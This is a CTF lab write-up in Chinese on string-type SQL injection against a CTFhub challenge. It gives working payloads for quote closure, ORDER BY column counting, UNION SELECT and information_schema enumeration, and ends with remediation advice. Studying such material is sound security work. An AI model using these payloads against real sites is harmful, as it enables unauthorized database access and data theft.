---
layout: post
title: "CTFhub15｜字符型注入"
date: 2026-12-10 15:36:00 +0800
categories: CTFhub
tags:
  - Web
  - writeup
  - SQL注入
  - 字符型注入
  - 引号闭合
  - UNION
  - information_schema
---

| layout | post |
| :--- | :--- |
| **title** | CTFhub15｜字符型注入 |
| **date** | 2026-12-10 |
| **categories** | CTFhub |
| **tags** | Web \| writeup \| SQL注入 \| 字符型注入 \| 引号闭合 \| UNION \| information_schema |

## 一、题目简介

Web SQL 注入方向题，属于字符型注入场景。页面提供 ID 输入框，参数被单引号包裹后拼进 SQL 语句。考点是：先用单引号闭合字符串、再构造 AND 真假条件判断注入，用 ORDER BY 确定列数，用 UNION SELECT 定位回显位置，最后借助 `information_schema` 查出库名、表名、列名，从存 flag 的表中取出数据。与整数型注入相比，字符型需要先处理引号闭合和多余引号的注释。

## 二、环境信息

靶场平台：https://www.ctfhub.com/

类型：Web SQL 注入 / 字符型注入 / 引号闭合 / UNION 联合查询 / information_schema 查表

操作环境：浏览器在 ID 输入框提交注入语句，页面回显拼接后的 SQL 与查询结果，逐步判断注入点、列数、回显位并取数。

## 三、复现步骤

1. 开启环境后访问根地址，页面标题为「SQL 字符型注入」，只有一个 ID 输入框。先输入 `1` 搜索，回显拼接后的 SQL：
   ```sql
   select * from news where id='1'
   ```
   并显示 `ID: 1`、`Data: ctfhub`，参数通过 URL `?id=1` 传递，`id` 两侧带单引号。

2. **判断注入是否存在（先闭合引号）**：后端结构为 `where id='[输入]'`，输入单引号先闭合前面的字符串，再接 AND 条件。
   - 输入 `1' AND '1'='1`，SQL 变为：
     ```sql
     select * from news where id='1' AND '1'='1'
     ```
     前后引号配对，`'1'='1'` 恒真，正常回显；
   - 输入 `1' AND '1'='2`，SQL 变为：
     ```sql
     select * from news where id='1' AND '1'='2'
     ```
     `'1'='2'` 恒假，回显消失。

   真有结果、假没结果，说明 `id` 参数存在字符型注入。

3. **用 ORDER BY 判断列数**：字符型闭合后，原 SQL 末尾残留一个单引号，用注释符 `-- `（`--` 后带空格）注释掉。依次输入：
   - `1' ORDER BY 2-- `：正常回显；
   - `1' ORDER BY 3-- `：回显消失。

   说明这条查询一共 **2 列**。

4. **用 UNION SELECT 确定回显位置**，输入不存在的 id `-1` 让原查询为空：
   ```
   -1' UNION SELECT 1,2-- 
   ```
   拼接后：
   ```sql
   select * from news where id='-1' UNION SELECT 1,2-- '
   ```
   页面 `ID:` 行显示 `1`，`Data:` 行显示 `2`，即第一列对应 ID 行、第二列对应 Data 行，两列都会回显。

5. **查当前数据库名**，把第二列换成 `database()`：
   ```
   -1' UNION SELECT 1,database()-- 
   ```
   返回库名：`sqli`。

6. **列出当前库的表名**，查询 `information_schema.tables`：
   ```
   -1' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- 
   ```
   返回表名：`flag`、`news`。

7. **查 flag 表的列名**，查询 `information_schema.columns`：
   ```
   -1' UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name='flag'-- 
   ```
   返回列名：`flag`。

8. **取出 flag**：
   ```
   -1' UNION SELECT 1,flag FROM flag-- 
   ```
   页面 `Data:` 行返回：
   ```
   ctfhub{7e53bcc2bbf7cd12d7a125be}
   ```

9. 复制该 flag 回到题目页面提交。

## 四、原理分析

**字符型注入的成因**：后端把用户输入拼进 SQL 的字符串位置，参数两侧用单引号包裹，且没有使用预编译语句或类型校验。输入被数据库当作 SQL 语法解析执行，从而可以构造条件读取其他数据。

**引号闭合的作用**：原 SQL 为 `where id='[输入]'`。输入一个单引号后，前面的字符串被闭合，后面的 AND 条件才能作为 SQL 条件生效；同时末尾残留的原始单引号需要用 `-- ` 注释，避免引号不配对导致语法错误。AND 条件两侧也用引号配对，如 `'1'='1'`，保证语句结构完整。

**与整数型注入的区别**：整数型参数两侧没有引号，注入语句直接拼接即可；字符型参数被引号包裹，必须先闭合引号，并处理多余引号的注释。两者在判断注入、测列数、定位回显位、查 information_schema 的后续流程上基本一致。

**ORDER BY 测列数**：`ORDER BY n` 按结果第 n 列排序，n 超过实际列数会报错或无结果，从小到大尝试即可得到查询列数，这也是 UNION 查询两边列数对齐的前提。

**UNION 找回显位**：`UNION` 合并两条查询结果，两边列数必须一致。用不存在的 id 让原查询为空，联合查询塞入的占位值 `1,2` 就会显示在页面上，确定可用于取数据的回显位置。

**information_schema 查表取列**：`information_schema` 是 MySQL 系统库，`tables` 记录表名与所属库（`table_name`、`table_schema`），`columns` 记录表与列的对应关系（`column_name`、`table_name`）。先定库、再列表、再列列，最后从目标表取值，是联合查询注入的标准流程。

## 五、修复方案

1. 使用参数化查询 / 预编译语句（Prepared Statement），把用户输入作为数据而非 SQL 语法拼接，从根本上避免注入。
2. 对输入做类型与格式校验，字符串参数不允许出现引号、注释符等 SQL 关键字与特殊字符。
3. 数据库账号遵循最小权限原则，不使用高权限账号连接业务库，限制可访问的库表。
4. 不在页面回显详细 SQL 错误信息，统一返回友好提示，减少注入信息泄露。
5. 上线前做 SQL 注入测试，必要时在 Web 层部署防护规则。

常用工具：浏览器、SQL 注入联合查询语句、`information_schema` 系统表、常见注入测试工具。
